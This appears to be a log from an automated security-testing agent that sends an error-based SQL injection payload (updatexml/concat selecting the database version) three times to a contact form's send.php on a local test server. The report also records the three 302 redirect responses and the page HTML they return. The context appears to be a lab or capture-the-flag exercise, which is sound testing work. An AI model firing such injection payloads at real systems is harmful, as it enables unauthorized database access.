# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: error_based_sqli_three_payload
- **Call ID**: 3JIURdc1fyh6tuFev3RTjIx8wFs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32858
body: name=test%27+AND+updatexml%281%2Cconcat%280x7e%2C%28SELECT+version%28%29%29%29%2C1%29--+-&email=test%40a.com&subject=1&message=1
concurrent: 3
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-code: "404"
https: auto
max-body-size: 4096
method: POST
paths: |-
    /send.php
    /send.php
    /send.php
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/3] /send.php -> Status: 302, Size: 18568 bytes
[info] [1/3] /send.php -> Status: 302, Size: 18568 bytes
[info] [3/3] /send.php -> Status: 302, Size: 18568 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1705948684.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /send.php
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 01:07:48 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)

--- Request #1 ---
Path: /send.php
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 01:07:48 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)

--- Request #3 ---
Path: /send.php
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 01:07:48 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /send.php                                          302      18568     
[info] 1      /send.php                                          302      18568     
[info] 3      /send.php                                          302      18568     
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
